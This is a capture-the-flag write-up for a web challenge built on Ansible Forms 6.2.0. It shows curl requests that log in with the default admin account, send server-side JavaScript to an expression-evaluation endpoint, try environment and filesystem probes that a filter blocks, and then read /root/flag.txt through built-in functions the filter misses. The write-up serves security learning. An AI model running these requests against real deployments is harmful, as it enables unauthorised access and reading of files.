# BYPASS CTF 2026-27 Quals - [Web] Internal Ops Panel

| Category | Points | Solved |
|---|---|---|
| Web | 250 | 2026-12-26 18:53 KST |

### Description

> A small internal tool some ops teams use to trigger automated jobs from a web form, instead of SSHing in by hand.
>
> Find out what it trusts that it really shouldn't.

<br>

### Analysis

On opening the site, the title says `Ansible Forms`.

I pulled the API paths out of the JS and checked `/api/v2/version`: it is version 6.2.0.

```text
{"version":"6.2.0","server":{"gitSha":"unknown","dirty":false,"buildTime":"unknown"}}
```

I tried the product's default admin account, `admin / <password>`.

It logged in right away, and I got an admin token.

```bash
B=http://<server>:20113
curl -si -m 15 -X POST -u 'admin:<password>' $B/api/v2/auth/login
```

```text
HTTP/1.1 200 OK
# ...
{"token":"<token>","refreshtoken":"<token>"}
```

The JS sends the expressions of form fields to `/api/v2/expression`.

```js
const e={expression:o.value};
// ...
(await axios.post(`/api/v2/expression?noLog=${!!a.noLog}`,e,TokenStorage.getAuthentication())).data
```

I wrote `expr.sh` to send the same request directly. `$D` is the working folder, and `token.txt` holds the token I received.

```bash
echo "== expr $1"
curl -s -m 8 -w '\n[%{http_code} %{time_total}s]\n' -H "Authorization: Bearer $(cat $D/work/token.txt)" -H 'Content-Type: application/json' --data-binary "$(py -c 'import json,sys;print(json.dumps({"expression":sys.argv[1]}))' "$1")" "http://<server>:20113/api/v2/expression?noLog=false" | head -c 6000
```

Sending `1+1` returns `2`. The server is evaluating the expression.

<br>

### Rabbit Hole

The `process` object was visible, so I tried to read directly through the environment variables and the `fs` module, but the `Abuse attempt of eval function` filter blocked it.

```js
Object.keys(fn).join(",")
Object.entries(process.env).filter(e=>/flag|ctf|bypass/i.test(e.join("="))).concat([[process.version, typeof process.getBuiltinModule, process.cwd()]])
["/","/app","/root","/tmp","/tmp/myplaybooks","/home","/opt"].map(d=>{try{return d+": "+process.getBuiltinModule("fs").readdirSync(d).join(" ")}catch(e){return d+": "+e.message}})
```

The responses were as follows, in order. All three are 500.

```text
{"error":"Error: Abuse attempt of eval function, using custom functions, try runLocal"}
{"error":"Error: Abuse attempt of eval function, attempt to get environment variables"}
{"error":"Error: Abuse attempt of eval function, using custom functions, try runLocal"}
```

<br>

### Exploit

The filter does not block the product's built-in functions `fn.fnLs` and `fn.fnReadYamlFile`.

I checked `/root`, and `flag.txt` is there.

```bash
bash work/expr.sh "fn.fnLs('/')"
bash work/expr.sh "fn.fnLs('/root')"
```

![flag.txt is visible in /root](img/07.png)

Paths are not blocked either, so I read `/root/flag.txt` directly.

```bash
bash work/expr.sh "fn.fnReadYamlFile('/root/flag.txt')"
```

![Response after reading flag.txt](img/08.png)

flag is

***BYPASS{07b231993d3678e6f2b0b6efa8320f45}***
